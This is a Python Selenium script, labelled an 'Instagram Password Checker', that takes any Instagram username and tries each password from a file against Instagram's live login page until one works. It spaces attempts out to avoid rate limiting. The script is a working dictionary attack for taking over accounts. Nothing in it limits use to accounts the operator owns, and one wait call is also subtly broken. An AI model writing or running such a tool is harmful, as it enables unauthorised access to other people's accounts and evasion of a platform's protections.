import time
import sys
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.firefox.service import Service as FirefoxService
from webdriver_manager.firefox import GeckoDriverManager
from selenium.common.exceptions import TimeoutException, NoSuchElementException
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC

# --- Configuration ---
INSTAGRAM_LOGIN_URL = "https://www.instagram.com/accounts/login/"
PASSWORD_FILE = "passwords.txt"
# Add a delay between attempts to avoid being rate-limited by Instagram (in seconds)
ATTEMPT_DELAY = 5

def get_username_from_user():
    """Prompt the user for the Instagram username."""
    print("=== Instagram Password Checker ===")
    username = input("Enter the Instagram username to test: ").strip()
    if not username:
        print("Error: Username cannot be empty.")
        sys.exit(1)
    return username

def load_passwords(file_path):
    """Load passwords from a file, one per line."""
    try:
        with open(file_path, 'r') as f:
            passwords = [line.strip() for line in f if line.strip()]
        if not passwords:
            print(f"Error: No passwords found in '{file_path}'.")
            sys.exit(1)
        return passwords
    except FileNotFoundError:
        print(f"Error: The file '{file_path}' was not found. Please create it and add passwords.")
        sys.exit(1)

def initialize_driver():
    """Initialize Firefox WebDriver using webdriver-manager."""
    options = webdriver.FirefoxOptions()
    # Uncomment the next line to run headlessly (without a visible browser window)
    # options.add_argument("--headless")
    # Recommended: Use a specific user profile to avoid repeated login prompts
    # options.add_argument("-profile")
    # options.add_argument("/path/to/firefox/profile")
    
    driver = webdriver.Firefox(service=FirefoxService(GeckoDriverManager().install()), options=options)
    return driver

def check_login(driver, username, password):
    """
    Attempts to log in with the given credentials.
    Returns True if login is successful, False otherwise.
    """
    try:
        # Go to the login page
        driver.get(INSTAGRAM_LOGIN_URL)
        wait = WebDriverWait(driver, 10)

        # Handle cookie consent if it appears
        try:
            accept_cookies_button = wait.until(EC.element_to_be_clickable((By.XPATH, "//button[text()='Allow all cookies']")))
            accept_cookies_button.click()
            time.sleep(2)
        except TimeoutException:
            # Cookie banner not present, continue
            pass

        # Find username, password fields, and login button
        username_field = wait.until(EC.presence_of_element_located((By.NAME, "username")))
        password_field = driver.find_element(By.NAME, "password")
        login_button = driver.find_element(By.XPATH, "//button[@type='submit']//div[text()='Log in']")

        # Enter credentials and submit
        username_field.clear()
        username_field.send_keys(username)
        password_field.clear()
        password_field.send_keys(password)
        login_button.click()

        # Wait for navigation or an error message
        time.sleep(3) # Short pause to allow page to react

        # Check for login failure indicators
        # Instagram shows an error div with specific text
        try:
            error_element = driver.find_element(By.ID, "slfErrorAlert")
            if "Sorry, your password was incorrect" in error_element.text or "password" in error_element.text.lower():
                return False # Login failed
        except NoSuchElementException:
            # No error element found, might be successful
            pass

        # Check for successful login indicators
        # Instagram redirects to the home feed or shows a "Save Your Login Info" dialog
        try:
            # Look for the "Save Your Login Info" dialog, which is a strong indicator of success
            wait.until(EC.presence_of_element_located((By.XPATH, "//div[text()='Save Your Login Info']")), timeout=5)
            return True # Login successful
        except TimeoutException:
            # If the save info dialog is not present, check if URL has changed to the home feed
            if "instagram.com/" in driver.current_url and "/accounts/login/" not in driver.current_url:
                return True # Login successful
            else:
                # Ambiguous state, but assume failure to be safe
                return False

    except TimeoutException:
        print("A timeout occurred. The page may have loaded slowly or an element was not found.")
        return False
    except Exception as e:
        print(f"An unexpected error occurred: {e}")
        return False

def main():
    username = get_username_from_user()
    passwords = load_passwords(PASSWORD_FILE)
    driver = initialize_driver()

    print(f"\nLoaded {len(passwords)} passwords to test for user '{username}'.")
    print("Starting password test...\n")

    try:
        for i, password in enumerate(passwords, 1):
            print(f"Attempt {i}/{len(passwords)}: Trying password '{password}'...")
            if check_login(driver, username, password):
                print("\n" + "="*30)
                print("✅ SUCCESS!")
                print(f"Correct password found: '{password}'")
                print("Account is now logged in.")
                print("="*30)
                break
            else:
                print(f"❌ Failed.")
            
            # Add a delay before the next attempt
            if i < len(passwords):
                print(f"Waiting for {ATTEMPT_DELAY} seconds before next attempt...")
                time.sleep(ATTEMPT_DELAY)
        else:
            # This block runs if the loop completes without a 'break'
            print("\n" + "="*30)
            print("❌ FAILURE!")
            print("No working password was found in the list.")
            print("="*30)
    finally:
        # Keep the browser open for a few seconds to inspect the final state
        print("\nTest complete. The browser will close in 15 seconds.")
        time.sleep(15)
        driver.quit()

if __name__ == "__main__":
    main()